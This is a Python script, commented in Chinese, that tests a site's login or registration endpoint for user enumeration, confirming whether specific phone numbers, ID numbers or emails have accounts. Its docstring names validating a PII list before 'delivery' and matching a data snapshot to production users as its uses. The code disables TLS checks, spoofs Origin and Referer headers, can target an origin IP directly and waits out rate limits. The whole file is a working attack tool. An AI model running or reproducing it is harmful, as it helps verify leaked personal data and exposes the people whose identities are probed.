#!/usr/bin/env python3
"""三向 oracle 判据探针：证明某个标识（手机号/证件/邮箱）在目标平台是否真实存在。

适用：交付 PII 名单前自证、用户问「我这个号在不在库」、判断快照与生产是否同一批用户。
前提：目标存在一个「存在 vs 不存在返回不同 message」的端点（登录错密码 / 注册查重 / 找回密码）。

用法：
  python3 oracle_probe.py --base https://target --path /api/auth/login \
      --exist 13800000001 --exist 13800000002 \
      --fake 13911112222 --fake 13911113333 \
      --origin https://www.target.com

核心：响应里的中文是 \\uXXXX 转义形态，直接对 r.text 做中文 `in` 会比较失败，
把 10/10 存在误报成 0/10。本脚本一律先 json.loads 再取 message。
"""
import argparse
import json
import sys
import time

import requests

try:
    import urllib3

    urllib3.disable_warnings()
except Exception:
    pass

NOT_REG = ("未注册", "不存在", "not registered", "not found", "no such")
EXISTS = ("密码错误", "密码不正确", "账号或密码", "wrong password", "incorrect", "已存在", "already")
LIMIT = ("频繁", "稍后", "too many", "rate limit", "次数过多", "锁定", "locked")


def classify(msg):
    m = (msg or "").lower()
    if any(k.lower() in m for k in LIMIT):
        return "RATE_LIMITED"
    if any(k.lower() in m for k in NOT_REG):
        return "NOT_REGISTERED"
    if any(k.lower() in m for k in EXISTS):
        return "EXISTS"
    return "OTHER"


def probe(session, base, path, field, ident, extra, headers, tries=4):
    body = dict(extra)
    body[field] = ident
    for i in range(tries):
        try:
            r = session.post(base.rstrip("/") + path, json=body,
                             headers=headers, timeout=20, verify=False)
        except Exception as e:
            return "ERROR:" + type(e).__name__, ""
        try:
            j = json.loads(r.text)
        except Exception:
            return "NON_JSON:%s" % r.status_code, r.text[:120]
        msg = j.get("message") or json.dumps(j.get("errors") or {}, ensure_ascii=False)
        if "token" in r.text and not msg:
            return "HIT", r.text[:160]
        c = classify(msg)
        if c == "RATE_LIMITED":
            time.sleep(5 + i * 5)
            continue
        if c == "HIT":
            return c, msg[:160]
        return c, msg[:160]
    return "RATE_LIMITED", "exhausted retries"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="scheme://host[:port]，可指源站 IP")
    ap.add_argument("--path", default="/api/auth/login")
    ap.add_argument("--field", default="phone", help="标识字段名，如 phone / email / id_card")
    ap.add_argument("--pw-field", default="password")
    ap.add_argument("--pw", default="Zz_probe_9x!")
    ap.add_argument("--header", action="append", default=[], help="额外头，如 Host:www.x.com")
    ap.add_argument("--origin", default="")
    ap.add_argument("--exist", action="append", default=[], help="库内已知存在的标识（阳性对照）")
    ap.add_argument("--fake", action="append", default=[], help="随机编造的标识（阴性对照）")
    ap.add_argument("--sleep", type=float, default=1.2)
    a = ap.parse_args()

    if not a.exist or not a.fake:
        print("需要至少一个 --exist 和一个 --fake 才构成双向对照")
        sys.exit(2)

    headers = {"Accept": "application/json", "Content-Type": "application/json",
               "User-Agent": "Mozilla/5.0"}
    if a.origin:
        headers["Origin"] = a.origin
        headers["Referer"] = a.origin + "/"
    for h in a.header:
        k, _, v = h.partition(":")
        headers[k.strip()] = v.strip()

    s = requests.Session()
    s.verify = False

    extra = {a.pw_field: a.pw}
    rows = [("EXIST-control", x) for x in a.exist] + [("FAKE-control", x) for x in a.fake]

    results = []
    for kind, ident in rows:
        c, msg = probe(s, a.base, a.path, a.field, ident, extra, headers)
        results.append((kind, ident, c, msg))
        print("%-14s %-18s -> %-15s %s" % (kind, ident, c, msg))
        time.sleep(a.sleep)

    n_ex = sum(1 for k, _, _, _ in results if k == "EXIST-control")
    n_fk = sum(1 for k, _, _, _ in results if k == "FAKE-control")
    ok_ex = sum(1 for k, _, c, _ in results if k == "EXIST-control" and c in ("EXISTS", "HIT"))
    ok_fk = sum(1 for k, _, c, _ in results if k == "FAKE-control" and c == "NOT_REGISTERED")

    print("")
    print("阳性对照 %d/%d 判为 EXISTS" % (ok_ex, n_ex))
    print("阴性对照 %d/%d 判为 NOT_REGISTERED" % (ok_fk, n_fk))
    if ok_ex == n_ex and ok_fk == n_fk:
        print("VERDICT: oracle 可靠 — 可用于判定单个标识是否存在于该实例")
    else:
        print("VERDICT: oracle 不可靠或被打限流 — 不要据此下任何结论")


if __name__ == "__main__":
    main()
